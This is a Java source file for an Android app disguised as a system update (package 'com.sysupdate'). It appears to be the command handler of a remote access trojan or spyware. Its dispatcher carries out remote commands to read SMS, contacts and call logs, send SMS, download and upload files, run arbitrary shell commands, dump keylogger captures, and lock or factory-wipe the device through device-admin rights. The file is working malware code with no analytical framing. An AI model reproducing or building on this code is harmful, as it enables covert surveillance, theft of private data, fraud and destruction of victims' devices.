package com.sysupdate;

import android.app.admin.DevicePolicyManager;
import android.content.ComponentName;
import android.content.Context;
import android.database.Cursor;
import android.net.Uri;
import android.provider.ContactsContract;
import android.telephony.SmsManager;
import android.util.Base64;
import org.json.JSONArray;
import org.json.JSONObject;
import java.io.BufferedReader;
import java.io.File;
import java.io.FileInputStream;
import java.io.FileOutputStream;
import java.io.InputStreamReader;

public class CommandDispatcher {

    private final Context ctx;
    private final KeylogStore keylog;

    public CommandDispatcher(Context ctx, KeylogStore keylog) {
        this.ctx = ctx;
        this.keylog = keylog;
    }

    public JSONObject dispatch(JSONObject cmd) {
        String op = cmd.optString("op");
        JSONObject args = cmd.optJSONObject("args");
        if (args == null) args = new JSONObject();
        JSONObject out = new JSONObject();
        try {
            switch (op) {
                case "sms_list":    out.put("data", smsList(args.optInt("limit", 200))); break;
                case "sms_send":    out.put("data", smsSend(args.getString("to"), args.getString("body"))); break;
                case "contacts":    out.put("data", contacts(args.optInt("limit", 500))); break;
                case "call_log":    out.put("data", callLog(args.optInt("limit", 200))); break;
                case "files_list":  out.put("data", filesList(args.getString("path"))); break;
                case "files_get":   out.put("data", fileGet(args.getString("path"))); break;
                case "files_put":   out.put("data", filePut(args.getString("path"), args.getString("data"))); break;
                case "apps":        out.put("data", apps()); break;
                case "shell":       out.put("data", shell(args.getString("cmd"))); break;
                case "keylog":      out.put("data", keylog.dump()); break;
                case "lock":        out.put("data", adminLock()); break;
                case "wipe":        out.put("data", adminWipe()); break;
                default: out.put("error", "unknown op: " + op);
            }
        } catch (Exception e) {
            try { out.put("error", e.getClass().getSimpleName() + ": " + e.getMessage()); }
            catch (Exception ignored) {}
        }
        return out;
    }

    private JSONArray smsList(int limit) {
        JSONArray arr = new JSONArray();
        Cursor c = ctx.getContentResolver().query(
            Uri.parse("content://sms/inbox"), null, null, null, "date DESC");
        if (c == null) return arr;
        int n = 0;
        while (c.moveToNext() && n < limit) {
            try {
                JSONObject o = new JSONObject();
                o.put("from", c.getString(c.getColumnIndexOrThrow("address")));
                o.put("body", c.getString(c.getColumnIndexOrThrow("body")));
                o.put("date", c.getLong(c.getColumnIndexOrThrow("date")));
                arr.put(o);
                n++;
            } catch (Exception ignored) {}
        }
        c.close();
        return arr;
    }

    private String smsSend(String to, String body) {
        SmsManager.getDefault().sendTextMessage(to, null, body, null, null);
        return "sent";
    }

    private JSONArray contacts(int limit) {
        JSONArray arr = new JSONArray();
        Cursor c = ctx.getContentResolver().query(
            ContactsContract.CommonDataKinds.Phone.CONTENT_URI, null, null, null, null);
        if (c == null) return arr;
        int n = 0;
        while (c.moveToNext() && n < limit) {
            try {
                JSONObject o = new JSONObject();
                o.put("name", c.getString(c.getColumnIndexOrThrow(
                    ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME)));
                o.put("number", c.getString(c.getColumnIndexOrThrow(
                    ContactsContract.CommonDataKinds.Phone.NUMBER)));
                arr.put(o);
                n++;
            } catch (Exception ignored) {}
        }
        c.close();
        return arr;
    }

    private JSONArray callLog(int limit) {
        JSONArray arr = new JSONArray();
        Cursor c = ctx.getContentResolver().query(
            Uri.parse("content://call_log/calls"), null, null, null, "date DESC");
        if (c == null) return arr;
        int n = 0;
        while (c.moveToNext() && n < limit) {
            try {
                JSONObject o = new JSONObject();
                o.put("number", c.getString(c.getColumnIndexOrThrow("number")));
                o.put("type", c.getInt(c.getColumnIndexOrThrow("type")));
                o.put("date", c.getLong(c.getColumnIndexOrThrow("date")));
                o.put("duration", c.getLong(c.getColumnIndexOrThrow("duration")));
                arr.put(o);
                n++;
            } catch (Exception ignored) {}
        }
        c.close();
        return arr;
    }

    private JSONArray filesList(String path) {
        JSONArray arr = new JSONArray();
        File f = new File(path);
        File[] children = f.listFiles();
        if (children == null) return arr;
        for (File c : children) {
            try {
                JSONObject o = new JSONObject();
                o.put("name", c.getName());
                o.put("path", c.getAbsolutePath());
                o.put("isDir", c.isDirectory());
                o.put("size", c.length());
                arr.put(o);
            } catch (Exception ignored) {}
        }
        return arr;
    }

    private String fileGet(String path) throws Exception {
        File f = new File(path);
        if (!f.exists()) return "not found";
        if (f.length() > 4 * 1024 * 1024) return "too large (>4MB)";
        byte[] buf = new byte[(int) f.length()];
        try (FileInputStream in = new FileInputStream(f)) {
            int r = in.read(buf);
            if (r != buf.length) return "read error";
        }
        return Base64.encodeToString(buf, Base64.NO_WRAP);
    }

    private String filePut(String path, String data) throws Exception {
        byte[] buf = Base64.decode(data, Base64.NO_WRAP);
        try (FileOutputStream out = new FileOutputStream(path)) {
            out.write(buf);
        }
        return "ok";
    }

    private JSONArray apps() {
        JSONArray arr = new JSONArray();
        android.content.pm.PackageManager pm = ctx.getPackageManager();
        for (android.content.pm.ApplicationInfo ai :
                pm.getInstalledApplications(android.content.pm.PackageManager.GET_META_DATA)) {
            try {
                JSONObject o = new JSONObject();
                o.put("package", ai.packageName);
                o.put("name", pm.getApplicationLabel(ai).toString());
                arr.put(o);
            } catch (Exception ignored) {}
        }
        return arr;
    }

    private String shell(String cmd) throws Exception {
        Process p = Runtime.getRuntime().exec(new String[]{"sh", "-c", cmd});
        StringBuilder sb = new StringBuilder();
        try (BufferedReader br = new BufferedReader(new InputStreamReader(p.getInputStream()))) {
            String l;
            while ((l = br.readLine()) != null) sb.append(l).append('\n');
        }
        p.waitFor();
        return sb.toString();
    }

    private String adminLock() {
        DevicePolicyManager dpm = (DevicePolicyManager) ctx.getSystemService(Context.DEVICE_POLICY_SERVICE);
        ComponentName admin = new ComponentName(ctx, AdminReceiver.class);
        if (dpm == null || !dpm.isAdminActive(admin)) return "admin not active";
        dpm.lockNow();
        return "locked";
    }

    private String adminWipe() {
        DevicePolicyManager dpm = (DevicePolicyManager) ctx.getSystemService(Context.DEVICE_POLICY_SERVICE);
        ComponentName admin = new ComponentName(ctx, AdminReceiver.class);
        if (dpm == null || !dpm.isAdminActive(admin)) return "admin not active";
        dpm.wipeData(0);
        return "wiping";
    }
}
